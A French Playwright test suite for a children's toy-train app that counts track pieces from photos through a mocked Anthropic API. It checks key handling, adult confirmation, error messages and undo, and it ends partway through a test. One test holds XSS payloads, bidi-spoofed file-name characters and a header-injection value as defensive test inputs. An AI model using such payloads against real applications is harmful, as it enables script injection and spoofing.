import { arriver, recharger, deuxAppuis } from './entree'
import { expect, test, type Page, type Request, type Route } from '@playwright/test'
import { franchirLaPorte } from './porte'
import { CODES } from '../../src/vues/codeAdulte'
import { degage, focusDerriereLaBarre } from './barre'

/** Une fausse clé : aucun appel réel n'est fait, l'API est simulée par chaque test. */
const CLE = 'sk-ant-essai-0123456789-abcdefghijklmnop'
const API = 'https://api.anthropic.com/**'
const CORS = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' }

type Reponse = { status: number; body: unknown } | 'coupure'
type Simulation = Reponse | Promise<Reponse>

/** Simule l'API ; rend la liste des demandes reçues (hors pré-vérification du navigateur). */
async function simuler(page: Page, reponse: (n: number) => Simulation): Promise<Request[]> {
  const recues: Request[] = []
  await page.route(API, async (route: Route) => {
    const demande = route.request()
    if (demande.method() === 'OPTIONS') return route.fulfill({ status: 204, headers: CORS })
    recues.push(demande)
    const r = await reponse(recues.length)
    if (r === 'coupure') return route.abort('internetdisconnected')
    return route.fulfill({ status: r.status, headers: CORS, contentType: 'application/json', body: JSON.stringify(r.body) })
  })
  return recues
}

function message(texte: string, arret = 'end_turn') {
  return {
    status: 200,
    body: {
      id: 'msg_essai',
      type: 'message',
      role: 'assistant',
      model: 'claude-opus-5-6',
      content: texte === '' ? [] : [{ type: 'text', text: texte }],
      stop_reason: arret,
      stop_sequence: null,
      usage: { input_tokens: 10, output_tokens: 10 },
    },
  }
}

function comptage(photos: unknown[]) {
  return message(JSON.stringify({ photos }))
}

function erreur(status: number, type: string, texte = 'essai') {
  return { status, body: { type: 'error', error: { type, message: texte } } }
}

/** Une image dessinée en mémoire : aucune vraie photo dans le dépôt. */
async function image(page: Page, nom: string, fond = '#3f9a6f', largeur = 1600, hauteur = 1200) {
  const donnees = await page.evaluate(
    ({ fond, largeur, hauteur }) => {
      const c = document.createElement('canvas')
      c.width = largeur
      c.height = hauteur
      const ctx = c.getContext('2d')!
      ctx.fillStyle = fond
      ctx.fillRect(0, 0, largeur, hauteur)
      ctx.fillStyle = '#e6c88f'
      for (let i = 0; i < 4; i++) ctx.fillRect(largeur / 10, hauteur / 8 + (i * hauteur) / 5, (largeur * 2) / 3, hauteur / 10)
      return c.toDataURL('image/png').split(',')[1]!
    },
    { fond, largeur, hauteur },
  )
  return { name: nom, mimeType: 'image/png', buffer: Buffer.from(donnees, 'base64') }
}

const onglet = (page: Page, nom: string) => page.getByRole('navigation').getByRole('button', { name: nom })
const nombre = (page: Page, piece: string) => page.getByLabel(`Nombre de pièces : ${piece}`)
const ligne = (page: Page, nom: string) => page.locator('.piece', { hasText: nom })

async function saisirCle(page: Page, options: { seSouvenir?: boolean; cle?: string } = {}) {
  await arriver(page)
  await onglet(page, 'Réglages').click()
  await franchirLaPorte(page)
  const champ = page.getByLabel('Clé Anthropic')
  await expect(champ).toHaveAttribute('type', 'password')
  await champ.pressSequentially(options.cle ?? CLE)
  if (options.seSouvenir) await page.getByLabel('Se souvenir de la clé sur cet appareil').check()
  await page.getByRole('button', { name: 'Enregistrer la clé' }).click()
  await expect(page.locator('#cle-retour')).toHaveText(
    options.seSouvenir ? 'Clé enregistrée sur cet appareil.' : 'Clé gardée en mémoire jusqu’à la fermeture de l’application.',
  )
}

async function ouvrirComptage(page: Page) {
  await onglet(page, 'Mes rails').click()
  await page.getByRole('button', { name: 'Compter avec des photos' }).click()
}

async function choisirPhotos(page: Page, combien: number) {
  await ouvrirComptage(page)
  const fichiers = []
  for (let i = 0; i < combien; i++) fichiers.push(await image(page, `rails-${i + 1}.png`))
  await page.getByLabel('Choisir des photos').setInputFiles(fichiers)
  await expect(page.locator('.photos img')).toHaveCount(combien)
  // Une grande photo ne doit pas élargir la page : sinon les boutons se retrouvent hors d'atteinte.
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(page.viewportSize()!.width)
}

const OUI = 'Oui, envoyer et payer'

/** L'envoi demande toujours deux gestes : le bouton, puis la confirmation de l'adulte. */
async function envoyer(page: Page, bouton = 'Envoyer et compter') {
  await page.getByRole('button', { name: bouton }).click()
  await confirmer(page)
}

/** L'adulte lit le nombre écrit en lettres et le tape en chiffres : un enfant qui ne lit pas ne passe pas. */
async function confirmer(page: Page) {
  const ecrit = (await page.locator('.envoi .mot').textContent()) ?? ''
  const code = CODES.find(([lettres]) => lettres === ecrit)
  expect(code, `nombre inconnu : ${ecrit}`).toBeDefined()
  await page.getByLabel(/tapez en chiffres/).pressSequentially(String(code![1]))
  await page.getByRole('button', { name: OUI }).click()
}

/** Vrai si l'élément est entièrement dans la fenêtre, au-dessus du menu du bas. */
async function sousLesYeux(page: Page, selecteur: string) {
  return page.evaluate((sel) => {
    const r = document.querySelector(sel)!.getBoundingClientRect()
    const menu = document.querySelector('.train')?.getBoundingClientRect().top ?? window.innerHeight
    return r.top >= 0 && r.bottom <= menu + 1
  }, selecteur)
}

test('sans clé, le bouton explique où la saisir et y mène', async ({ page }) => {
  await arriver(page)
  await page.getByRole('button', { name: 'Compter avec des photos' }).click()
  await expect(page.getByRole('heading', { name: 'Il manque une clé' })).toBeVisible()
  await expect(page.locator('input[type=file]')).toHaveCount(0)
  const bouton = page.getByRole('button', { name: 'Saisir ma clé' })
  // Un bouton d'une seule ligne, comme les autres.
  expect((await bouton.boundingBox())!.height).toBeLessThan(70)
  await bouton.click()
  await expect(page.getByRole('heading', { level: 1, name: 'Réglages' })).toBeVisible()
  // La porte des grands d'abord ; une fois franchie, on arrive bien sur le champ de la clé.
  await franchirLaPorte(page)
  await expect(page.getByLabel('Clé Anthropic')).toBeFocused()
})

test('deux photos comptées, relues, corrigées puis ajoutées à la caisse, et annulables', async ({ page }) => {
  const erreurs: string[] = []
  page.on('pageerror', (e) => erreurs.push(String(e)))
  const recues = await simuler(page, () =>
    comptage([
      { numero: 1, pieces: [{ id: 'droite-longue', quantite: 4, confiance: 'faible' }, { id: 'courbe-grande', quantite: 8, confiance: 'moyenne' }], remarques: [] },
      { numero: 2, pieces: [{ id: 'droite-longue', quantite: 2, confiance: 'sure' }, { id: 'arbre', quantite: 3, confiance: 'sure' }], remarques: ['Deux pièces se chevauchent.'] },
    ]),
  )
  await saisirCle(page)
  await onglet(page, 'Mes rails').click()
  await page.getByRole('button', { name: /Ajouter Lillabo 20/ }).click()
  await expect(nombre(page, 'Droite longue')).toHaveValue('2')

  await ouvrirComptage(page)
  // Sans photo : une seule action principale, et les conseils.
  await expect(page.locator('.bouton.principal')).toHaveText('Prendre une photo')
  await expect(page.locator('.conseils')).toBeVisible()
  // Une photo de téléphone, plus grande que ce qui est envoyé.
  await page.getByLabel('Choisir des photos').setInputFiles([await image(page, 'a.png', '#3f9a6f', 4032, 3024), await image(page, 'b.png')])
  await expect(page.locator('.photos img')).toHaveCount(2)
  // Le champ de prise de vue est celui que le téléphone ouvre sur l'appareil photo.
  await expect(page.locator('input[type=file][accept="image/*"][capture="environment"][multiple]')).toHaveCount(1)
  // Les conseils se replient : le bouton d'envoi est sous les yeux, au-dessus du menu.
  await expect(page.locator('.conseils')).toHaveCount(0)
  await expect(page.locator('.bouton.principal')).toHaveText('Envoyer et compter')
  expect(await sousLesYeux(page, '.bouton.principal')).toBe(true)

  // Avant l'envoi, l'adulte confirme : ce qui part, où, ce qu'Anthropic en fait, et qui paie.
  await page.getByRole('button', { name: 'Envoyer et compter' }).click()
  const envoi = page.locator('.envoi')
  await expect(envoi).toBeFocused()
  await expect(envoi).toContainText('Vos 2 photos, la liste des pièces et les mesures de vos rails partent chez Anthropic')
  await expect(envoi).toContainText('peut les conserver, selon ses propres règles')
  await expect(envoi.getByRole('link', { name: 'ses propres règles' })).toHaveAttribute('href', 'https://www.anthropic.com/legal/privacy')
  await expect(envoi).toContainText('un autre de ses modèles')
  await expect(envoi).toContainText('Chaque envoi est facturé sur votre compte Anthropic')
  await expect(envoi).not.toContainText('Rien d’autre ne part,')
  expect(await sousLesYeux(page, '.envoi .bouton.principal')).toBe(true)
  expect(recues).toHaveLength(0)
  await page.getByRole('button', { name: 'Ne pas envoyer' }).click()
  await expect(envoi).toHaveCount(0)
  expect(recues).toHaveLength(0)

  await envoyer(page)
  await expect(page.getByRole('heading', { level: 1, name: 'Relire le comptage' })).toBeVisible()

  // La demande : la clé dans son en-tête, deux images JPEG réduites, le modèle et la sortie structurée.
  expect(recues).toHaveLength(1)
  const demande = recues[0]!
  expect(new URL(demande.url()).pathname).toBe('/v1/messages')
  expect(demande.url()).not.toContain(CLE)
  const entetes = await demande.allHeaders()
  expect(entetes['authorization']).toBe(`Bearer ${CLE}`)
  expect(entetes['anthropic-dangerous-direct-browser-access']).toBe('true')
  const corps = demande.postDataJSON()
  expect(JSON.stringify(corps)).not.toContain(CLE)
  expect(corps.model).toBe('claude-opus-5-6')
  expect(corps.output_config.format.type).toBe('json_schema')
  const images = corps.messages[0].content.filter((b: { type: string }) => b.type === 'image')
  expect(images).toHaveLength(2)
  for (const i of images) {
    expect(i.source.media_type).toBe('image/jpeg')
    // Un JPEG encodé commence toujours par ces caractères.
    expect(i.source.data.startsWith('/9j/')).toBe(true)
  }
  // La grande photo est partie réduite, proportions gardées ; la petite n'a pas été agrandie.
  const tailles = await page.evaluate(
    (donnees: string[]) =>
      Promise.all(
        donnees.map(async (d) => {
          const b = await createImageBitmap(await (await fetch(`data:image/jpeg;base64,${d}`)).blob())
          return [b.width, b.height]
        }),
      ),
    images.map((i: { source: { data: string } }) => i.source.data),
  )
  expect(tailles).toEqual([[2016, 1512], [1600, 1200]])

  // La relecture : quantités additionnées, confiance la plus basse (même annoncée en premier), remarque située.
  await expect(page.getByText('17 pièces dans ce comptage')).toBeVisible()
  await expect(page.getByRole('button', { name: 'Photos', exact: true })).toBeVisible()
  await expect(page.locator('.photos.petites img')).toHaveCount(2)
  await expect(nombre(page, 'Droite longue')).toHaveValue('6')
  await expect(nombre(page, 'Grande courbe')).toHaveValue('8')
  await expect(nombre(page, 'Arbre')).toHaveValue('3')
  await expect(ligne(page, 'Droite longue').locator('.confiance')).toHaveText('À recompter')
  await expect(ligne(page, 'Grande courbe').locator('.confiance')).toHaveText('À vérifier')
  await expect(ligne(page, 'Arbre').locator('.confiance')).toHaveText('Sûr')
  await expect(page.getByText('Photo 2 : Deux pièces se chevauchent.')).toBeVisible()
  // Les pièces vues d'abord ; les autres sont repliées, sans mention de confiance.
  await expect(page.locator('.page > .pieces .piece')).toHaveCount(3)
  await expect(nombre(page, 'Tunnel')).toBeHidden()
  // Le catalogue a vingt-trois sortes de pièces : trois vues, vingt non.
  await page.getByText('Pièces pas vues sur les photos (20)').click()
  await expect(nombre(page, 'Tunnel')).toHaveValue('0')
  await expect(ligne(page, 'Tunnel').locator('.confiance')).toHaveCount(0)

  // Le parent corrige avec les mêmes compteurs que la caisse.
  await page.getByRole('button', { name: 'Retirer une pièce : Droite longue' }).click()
  await page.getByRole('button', { name: 'Ajouter une pièce : Tunnel' }).click()
  await expect(nombre(page, 'Droite longue')).toHaveValue('5')

  await page.getByRole('button', { name: 'Ajouter à la caisse' }).click()
  await expect(page.getByRole('heading', { level: 1, name: 'Mes rails' })).toBeVisible()
  // L'annulation est sous les yeux et sous le doigt, d'où qu'on vienne dans la relecture.
  const bandeau = page.locator('.annulation')
  await expect(bandeau).toBeFocused()
  expect(await page.evaluate(() => window.scrollY)).toBe(0)
  expect(await sousLesYeux(page, '.annulation')).toBe(true)
  await expect(nombre(page, 'Droite longue')).toHaveValue('7')
  await expect(nombre(page, 'Grande courbe')).toHaveValue('20')
  await expect(nombre(page, 'Tunnel')).toHaveValue('2')
  await expect(nombre(page, 'Arbre')).toHaveValue('3')
  // Rien n'attend plus d'être relu.
  await expect(page.getByRole('button', { name: 'Relire le comptage' })).toHaveCount(0)

  await page.getByRole('button', { name: 'Annuler ce changement' }).click()
  await expect(nombre(page, 'Droite longue')).toHaveValue('2')
  await expect(nombre(page, 'Grande courbe')).toHaveValue('12')
  await expect(nombre(page, 'Arbre')).toHaveValue('0')
  expect(erreurs).toEqual([])
})

test('« Remplacer la caisse » demande confirmation, remplace tout, et s’annule même après rechargement', async ({ page }) => {
  await simuler(page, () => comptage([{ numero: 1, pieces: [{ id: 'gare', quantite: 1, confiance: 'sure' }, { id: 'droite-courte', quantite: 5, confiance: 'sure' }], remarques: [] }]))
  await saisirCle(page)
  await onglet(page, 'Mes rails').click()
  await page.getByRole('button', { name: /Ajouter Lillabo 50/ }).click()
  const avant = await page.evaluate(() => JSON.parse(localStorage.getItem('tchoutchou-v1')!).state.inventaire as Record<string, number>)
  const total = Object.values(avant).reduce((s, q) => s + q, 0)
  await choisirPhotos(page, 1)
  await envoyer(page)

  // Un appui ne suffit pas, et le bouton n'a pas le poids du bouton voulu.
  const remplacer = page.getByRole('button', { name: 'Remplacer la caisse…' })
  await expect(remplacer).toHaveClass(/discret/)
  await remplacer.click()
  const question = page.locator('.question')
  await expect(question).toBeFocused()
  await expect(question).toContainText(`La caisse contient ${total} pièces : tout sera retiré, et remplacé par les 6 pièces de ce comptage.`)
  expect(await page.evaluate(() => JSON.parse(localStorage.getItem('tchoutchou-v1')!).state.inventaire)).toEqual(avant)
  await page.getByRole('button', { name: 'Non, garder la caisse' }).click()
  await expect(question).toHaveCount(0)
  await expect(page.getByRole('heading', { level: 1, name: 'Relire le comptage' })).toBeVisible()

  await remplacer.click()
  await page.getByRole('button', { name: 'Oui, remplacer' }).click()
  await expect(page.getByText('6 pièces dans la caisse, dont 5 rails.')).toBeVisible()
  await expect(nombre(page, 'Grande courbe')).toHaveValue('0')
  await expect(nombre(page, 'Droite courte')).toHaveValue('5')

  // Un parent qui arrive plus tard, page rechargée, peut encore revenir en arrière.
  await recharger(page)
  await page.getByRole('button', { name: 'Annuler ce changement' }).click()
  await expect(nombre(page, 'Grande courbe')).toHaveValue('10')
  await expect(nombre(page, 'Droite courte')).toHaveValue('5')
})

const UN_ARBRE = JSON.stringify({ photos: [{ numero: 1, pieces: [{ id: 'arbre', quantite: 1, confiance: 'sure' }], remarques: [] }] })

const ECHECS: Array<{ nom: string; reponse: Reponse; texte: string; reessayer?: false }> = [
  { nom: 'clé refusée (401)', reponse: erreur(401, 'authentication_error'), texte: 'La clé a été refusée', reessayer: false },
  { nom: 'clé sans droit (403)', reponse: erreur(403, 'permission_error'), texte: 'n’a pas accès au modèle', reessayer: false },
  { nom: 'compte sans crédit (402)', reponse: erreur(402, 'billing_error'), texte: 'n’a plus de crédit' },
  { nom: 'compte sans crédit (400)', reponse: erreur(400, 'invalid_request_error', 'Your credit balance is too low to access the API.'), texte: 'n’a plus de crédit' },
  { nom: 'limite du compte (429)', reponse: erreur(429, 'rate_limit_error'), texte: 'a atteint sa limite' },
  { nom: 'service surchargé (529)', reponse: erreur(529, 'overloaded_error'), texte: 'est surchargé ou en panne' },
  { nom: 'service en panne (500)', reponse: erreur(500, 'api_error'), texte: 'est surchargé ou en panne' },
  { nom: 'demande refusée sans raison connue (400)', reponse: erreur(400, 'invalid_request_error'), texte: 'Le service a refusé la demande', reessayer: false },
  { nom: 'modèle retiré (404)', reponse: erreur(404, 'not_found_error'), texte: 'Réessayer n’y changera rien', reessayer: false },
  { nom: 'photos trop lourdes (413)', reponse: erreur(413, 'request_too_large'), texte: 'trop lourdes pour un seul envoi' },
  { nom: 'refus sans raison connue (409)', reponse: erreur(409, 'conflit'), texte: 'L’analyse n’a pas abouti' },
  // La demande est partie avant la coupure : le message ne peut pas promettre le contraire.
  { nom: 'connexion coupée en route', reponse: 'coupure', texte: 'La connexion a été coupée en route' },
  { nom: 'refus du modèle', reponse: message('', 'refusal'), texte: 'Le modèle a refusé' },
  { nom: 'réponse qui n’est pas du JSON', reponse: message('Voici : 3 arbres et <b>2</b> gares'), texte: 'La réponse était illisible' },
  { nom: 'réponse JSON sans la bonne forme', reponse: message('{"arbre": 3}'), texte: 'La réponse était illisible' },
  // Le texte est entier et lisible : seule la raison d'arrêt dit que la réponse a été coupée.
  { nom: 'réponse coupée', reponse: message(UN_ARBRE, 'max_tokens'), texte: 'La réponse était illisible' },
]

for (const echec of ECHECS) {
  test(`${echec.nom} : un message clair, les photos gardées, et l’on peut renvoyer`, async ({ page }) => {
    let panne = true
    const recues = await simuler(page, () =>
      panne ? echec.reponse : comptage([{ numero: 1, pieces: [{ id: 'arbre', quantite: 2, confiance: 'sure' }], remarques: [] }]),
    )
    await saisirCle(page)
    await choisirPhotos(page, 2)
    await envoyer(page)

    const alerte = page.getByRole('alert')
    await expect(alerte).toContainText(echec.texte, { timeout: 20_000 })
    await expect(alerte).toContainText('Vos photos sont toujours là')
    // Ni la clé ni le message technique du service ne sont montrés.
    await expect(page.locator('body')).not.toContainText(CLE)
    await expect(page.locator('body')).not.toContainText('essai')
    await expect(page.locator('body')).not.toContainText('credit balance')
    await expect(page.locator('.photos img')).toHaveCount(2)
    // Un seul bouton pour renvoyer les mêmes photos.
    await expect(page.getByRole('button', { name: /^(Réessayer|Envoyer et compter)$/ })).toHaveCount(1)
    // Un appui, une demande : l'application ne renvoie jamais d'elle-même une analyse payante.
    expect(recues).toHaveLength(1)
    // Le message et ses boutons sont sous les yeux, pas deux écrans plus bas.
    expect(await sousLesYeux(page, '[role=alert]')).toBe(true)

    // L'écran n'est pas bloqué : le même envoi réussit dès que la panne cesse, toujours après confirmation.
    panne = false
    if (echec.reessayer === false) {
      await expect(alerte.getByRole('button', { name: 'Réessayer' })).toHaveCount(0)
      if (echec.texte.startsWith('La clé')) await expect(alerte.getByRole('button', { name: 'Ouvrir Réglages' })).toBeVisible()
      await envoyer(page)
    } else {
      await alerte.getByRole('button', { name: 'Réessayer' }).click()
      expect(recues).toHaveLength(1)
      await confirmer(page)
    }
    await expect(page.getByRole('heading', { level: 1, name: 'Relire le comptage' })).toBeVisible()
    await expect(nombre(page, 'Arbre')).toHaveValue('2')
    expect(recues).toHaveLength(2)
  })
}

test('une réponse hostile est bornée, triée et affichée comme du texte', async ({ page }) => {
  const alertes: string[] = []
  page.on('dialog', (d) => {
    alertes.push(d.message())
    void d.dismiss()
  })
  await simuler(page, () =>
    comptage([
      {
        numero: 1,
        pieces: [
          { id: 'aiguillage-pirate', quantite: 7, confiance: 'sure' },
          { id: 'arbre', quantite: 1e9, confiance: 'sure' },
          { id: 'gare', quantite: -5, confiance: 'sure' },
          { id: 'pilier', quantite: 2.7, confiance: 'certaine' },
          { id: 'tunnel', quantite: 3, confiance: 'sure' },
        ],
        remarques: ['<script>window.pirate = 1</script><img src=x onerror="window.pirate = 2">', 'x'.repeat(5000), 'abc\u202Egpj.exe \u2066x\u2069 \u200B\u200F\uFEFFfin'],
      },
    ]),
  )
  await saisirCle(page)
  // La caisse a déjà des arbres : la borne doit tenir aussi à l'addition.
  await onglet(page, 'Mes rails').click()
  for (let i = 0; i < 5; i++) await page.getByRole('button', { name: 'Ajouter une pièce : Arbre' }).click()
  await choisirPhotos(page, 1)
  await envoyer(page)
  await expect(page.getByRole('heading', { level: 1, name: 'Relire le comptage' })).toBeVisible()

  await expect(nombre(page, 'Arbre')).toHaveValue('999')
  await expect(ligne(page, 'Arbre').locator('.confiance')).toHaveText('À recompter')
  await expect(nombre(page, 'Pilier de pont')).toHaveValue('2')
  await expect(ligne(page, 'Pilier de pont').locator('.confiance')).toHaveText('À recompter')
  await page.getByText(/Pièces pas vues sur les photos/).click()
  await expect(nombre(page, 'Gare ou maison')).toHaveValue('0')
  // Toutes les pièces du catalogue, et rien d'autre.
  await expect(page.locator('.pieces .piece')).toHaveCount(23)
  await expect(page.locator('body')).not.toContainText('aiguillage-pirate')

  // La remarque est du texte : la balise se lit, elle ne s'exécute pas.
  await page.getByText('4 remarques').click()
  await expect(page.getByText('Une pièce inconnue n’a pas été comptée.')).toBeVisible()
  const remarques = page.locator('.remarques li')
  await expect(remarques.first()).toHaveText('<script>window.pirate = 1</script><img src=x onerror="window.pirate = 2">')
  expect(await page.locator('.remarques script, .remarques img').count()).toBe(0)
  expect(await page.evaluate(() => (window as unknown as { pirate?: number }).pirate)).toBeUndefined()
  expect((await remarques.nth(1).textContent()) ?? '').toHaveLength(200)
  // Les caractères qui retournent le sens de lecture ou ne se voient pas sont retirés.
  expect(await remarques.nth(2).textContent()).toBe('abc gpj.exe x fin')
  expect(alertes).toEqual([])

  // Une saisie démesurée dans la relecture est bornée elle aussi ; le champ garde ce qui est tapé.
  await nombre(page, 'Tunnel').click()
  await nombre(page, 'Tunnel').pressSequentially('5000')
  await expect(nombre(page, 'Tunnel')).toHaveValue('5000')
  await page.getByRole('heading', { level: 1 }).click()
  await expect(nombre(page, 'Tunnel')).toHaveValue('999')

  // Même versée sur une caisse qui en a déjà, la quantité reste dans les bornes de la caisse.
  await page.getByRole('button', { name: 'Ajouter à la caisse' }).click()
  await expect(nombre(page, 'Arbre')).toHaveValue('999')
  const garde = await page.evaluate(() => JSON.parse(localStorage.getItem('tchoutchou-v1')!).state.inventaire)
  expect(garde).toEqual({ arbre: 999, pilier: 2, tunnel: 999 })
})

test('« Remplacer » borne aussi ce qu’il verse', async ({ page }) => {
  await simuler(page, () => comptage([{ numero: 1, pieces: [{ id: 'tunnel', quantite: 3, confiance: 'sure' }], remarques: [] }]))
  await saisirCle(page)
  await choisirPhotos(page, 1)
  await envoyer(page)
  await expect(page.getByRole('heading', { level: 1, name: 'Relire le comptage' })).toBeVisible()
  // Un comptage gardé puis abîmé à la main ne doit pas entrer tel quel dans la caisse.
  await page.evaluate(() => {
    const r = JSON.parse(sessionStorage.getItem('tchoutchou-relecture')!)
    r.quantites.tunnel = 123456.7
    r.quantites['pas-une-piece'] = 4
    sessionStorage.setItem('tchoutchou-relecture', JSON.stringify(r))
  })
  await recharger(page)
  await page.getByRole('button', { name: 'Relire le comptage' }).click()
  await expect(nombre(page, 'Tunnel')).toHaveValue('999')
  await page.getByRole('button', { name: 'Remplacer la caisse…' }).click()
  await page.getByRole('button', { name: 'Oui, remplacer' }).click()
  expect(await page.evaluate(() => JSON.parse(localStorage.getItem('tchoutchou-v1')!).state.inventaire)).toEqual({ tunnel: 999 })
})

test('par défaut la clé ne vit qu’en mémoire : ni sur l’appareil, ni dans l’adresse, ni dans un lien de partage', async ({ page }) => {
  await simuler(page, () => comptage([{ numero: 1, pieces: [{ id: 'courbe-grande', quantite: 8, confiance: 'sure' }], remarques: [] }]))
  await saisirCle(page)
  // Une fois enregistrée, la clé n'est plus affichée nulle part.
  await expect(page.getByLabel('Clé Anthropic')).toHaveValue('')
  await expect(page.locator('body')).not.toContainText(CLE)
  await expect(page.locator('#cle-etat')).toContainText('Une clé est en mémoire, jusqu’à la fermeture de l’application.')

  await choisirPhotos(page, 1)
  await envoyer(page)
  await page.getByRole('button', { name: 'Ajouter à la caisse' }).click()
  await page.getByRole('button', { name: 'Chercher des circuits' }).click()
  await page.locator('.idee .apercu').first().click()
  // Le lien de partage est attrapé à la place du menu de partage du téléphone.
  await page.evaluate(() => {
    Object.defineProperty(navigator, 'share', { configurable: true, value: async (d: { url?: string }) => void ((window as unknown as { lienPartage?: string }).lienPartage = d.url) })
  })
  await page.locator('.partage summary').click()
  await page.getByRole('button', { name: 'Envoyer le lien' }).click()
  await expect.poll(() => page.evaluate(() => (window as unknown as { lienPartage?: string }).lienPartage ?? '')).toContain('#')

  const etat = await page.evaluate(() => ({
    garde: localStorage.getItem('tchoutchou-v1') ?? '',
    local: JSON.stringify(localStorage),
    cles: Object.keys(localStorage).sort(),
    session: JSON.stringify(sessionStorage),
    biscuits: document.cookie,
    adresse: location.href,
    lien: (window as unknown as { lienPartage?: string }).lienPartage ?? '',
    page: document.documentElement.outerHTML,
  }))
  expect(etat.garde).toContain('courbe-grande')
  expect(etat.local).not.toContain(CLE)
  // La seconde clé ne dit que la version dont les nouveautés ont été vues.
  expect(etat.cles).toEqual(['tchoutchou-v1', 'tchoutchou-version-vue'])
  expect(etat.session).not.toContain(CLE)
  expect(etat.biscuits).toBe('')
  expect(etat.adresse).not.toContain(CLE)
  expect(etat.lien).toContain('#')
  expect(etat.lien).not.toContain(CLE)
  expect(etat.page).not.toContain(CLE)
  expect(page.url()).not.toContain(CLE)

  // Page rechargée : la clé est oubliée, il faut la recoller.
  await recharger(page)
  await page.getByRole('button', { name: 'Compter avec des photos' }).click()
  await expect(page.getByRole('heading', { name: 'Il manque une clé' })).toBeVisible()
})

test('« Se souvenir » garde la clé sur l’appareil, en disant le risque ; une valeur abîmée est retirée', async ({ page }) => {
  await arriver(page)
  await onglet(page, 'Réglages').click()
  await franchirLaPorte(page)
  const caseSouvenir = page.getByLabel('Se souvenir de la clé sur cet appareil')
  await expect(caseSouvenir).not.toBeChecked()
  // Le risque se dit d'une phrase avant de cocher, puis en entier.
  await expect(page.locator('#cle-en-clair')).toContainText('Cochée, la clé est écrite en clair dans ce navigateur.')
  await caseSouvenir.check()
  await expect(page.locator('.cle')).toContainText('les extensions du navigateur, et les autres pages publiées à la même adresse que TchouTchou, peuvent la lire')

  await saisirCle(page, { seSouvenir: true })
  expect(await page.evaluate(() => ({ cle: localStorage.getItem('tchoutchou-cle'), biscuits: document.cookie }))).toEqual({ cle: CLE, biscuits: '' })
  await expect(page.locator('#cle-etat')).toContainText('Une clé est enregistrée sur cet appareil.')

  // À la prochaine ouverture, la clé est là, sans être montrée.
  await recharger(page)
  await onglet(page, 'Réglages').click()
  await franchirLaPorte(page)
  await expect(page.locator('#cle-etat')).toContainText('Une clé est enregistrée sur cet appareil.')
  await expect(page.getByLabel('Se souvenir de la clé sur cet appareil')).toBeChecked()
  await expect(page.locator('body')).not.toContainText(CLE)
  await ouvrirComptage(page)
  await expect(page.getByLabel('Choisir des photos')).toBeAttached()

  // Une valeur qui n'est pas une clé, glissée dans le stockage : ni utilisée, ni laissée en place.
  await page.evaluate(() => localStorage.setItem('tchoutchou-cle', 'abc\nX-Injecte: oui'))
  await recharger(page)
  await page.getByRole('button', { name: 'Compter avec des photos' }).click()
  await expect(page.getByRole('heading', { name: 'Il manque une clé' })).toBeVisible()
  expect(await page.evaluate(() => localStorage.getItem('tchoutchou-cle'))).toBeNull()
})

test('la clé s’efface et l’effacement s’annule ; ce qui n’est pas une clé Anthropic est refusé', async ({ page }) => {
  await saisirCle(page, { seSouvenir: true })
  await page.getByRole('button', { name: 'Effacer la clé' }).click()
  const retour = page.locator('#cle-retour')
  await expect(retour).toContainText('Clé effacée de cet appareil.')
  await expect(page.locator('#cle-etat')).toContainText('Aucune clé.')
  expect(await page.evaluate(() => localStorage.getItem('tchoutchou-cle'))).toBeNull()
  // Le focus ne retombe pas en haut de la page.
  await expect(page.getByLabel('Clé Anthropic')).toBeFocused()

  // Un enfant a effacé la clé : le parent la retrouve d'un geste, tant que l'application est ouverte.
  await retour.getByRole('button', { name: 'Annuler' }).click()
  await expect(page.locator('#cle-etat')).toContainText('Une clé est enregistrée sur cet appareil.')
  expect(await page.evaluate(() => localStorage.getItem('tchoutchou-cle'))).toBe(CLE)

  // Un mot de passe, ou du charabia tapé par un enfant, ne remplace pas la clé.
  const champ = page.getByLabel('Clé Anthropic')
  for (const faux of ['monmotdepassefacebook2024', 'azertyuiopqsdfghjklmwx', 'pas une clé']) {
    await champ.fill('')
    await champ.pressSequentially(faux)
    await page.getByRole('button', { name: 'Enregistrer la clé' }).click()
    await expect(retour).toContainText('Cela ne ressemble pas à une clé Anthropic')
    await expect(champ).toHaveAttribute('aria-invalid', 'true')
    expect(await page.evaluate(() => localStorage.getItem('tchoutchou-cle'))).toBe(CLE)
  }
  // Champ vide : l'erreur est dite, et le champ est bien marqué fautif.
  await champ.fill('')
  await page.getByRole('button', { name: 'Enregistrer la clé' }).click()
  await expect(retour).toContainText('Le champ est vide')
  await expect(champ).toHaveAttribute('aria-invalid', 'true')

  // Une autre clé remplace la première ; là encore, « Annuler » rend l'ancienne.
  await champ.pressSequentially('sk-ant-autre-0123456789-abcdefghijklmnop')
  await page.getByLabel('Afficher ce que j’ai collé').check()
  await expect(champ).toHaveAttribute('type', 'text')
  await page.getByRole('button', { name: 'Enregistrer la clé' }).click()
  expect(await page.evaluate(() => localStorage.getItem('tchoutchou-cle'))).toBe('sk-ant-autre-0123456789-abcdefghijklmnop')
  await expect(champ).toHaveAttribute('type', 'password')
  await retour.getByRole('button', { name: 'Annuler' }).click()
  expect(await page.evaluate(() => localStorage.getItem('tchoutchou-cle'))).toBe(CLE)
})

test('Réglages : le retour de la clé se lit au-dessus du menu, même sur un petit écran, et dit comment obtenir une clé', async ({ page }) => {
  await page.setViewportSize({ width: 640, height: 400 })
  await arriver(page)
  await onglet(page, 'Réglages').click()
  await franchirLaPorte(page)
  const champ = page.getByLabel('Clé Anthropic', { exact: true })
  // Le nom du champ est court ; l'aide et le retour lui sont rattachés.
  expect(await champ.evaluate((e) => (e as HTMLInputElement).labels?.[0]?.textContent)).toBe('Clé Anthropic')
  await expect(champ).toHaveAttribute('aria-describedby', 'cle-retour cle-etat')
  await expect(champ).toHaveAttribute('aria-invalid', 'false')
  // La zone de retour existe avant d'être remplie : un lecteur d'écran annonce ce qui y arrive.
  await expect(page.locator('#cle-retour[role=status]')).toHaveText('')
  // Un seul bouton rouge sur la page tant que le champ est vide.
  const enregistrer = page.getByRole('button', { name: 'Enregistrer la clé' })
  await expect(enregistrer).not.toHaveClass(/principal/)

  const etapes = page.locator('.etapes li')
  await expect(etapes).toHaveCount(3)
  await expect(page.locator('.etapes a')).toHaveAttribute('href', 'https://platform.claude.com/')
  await expect(page.locator('.etapes a')).toHaveAttribute('target', '_blank')
  await expect(page.locator('.cle')).toContainText('Un abonnement à Claude ne suffit pas')
  await expect(page.locator('.cle')).toContainText('Vous pouvez l’effacer ici à tout moment')

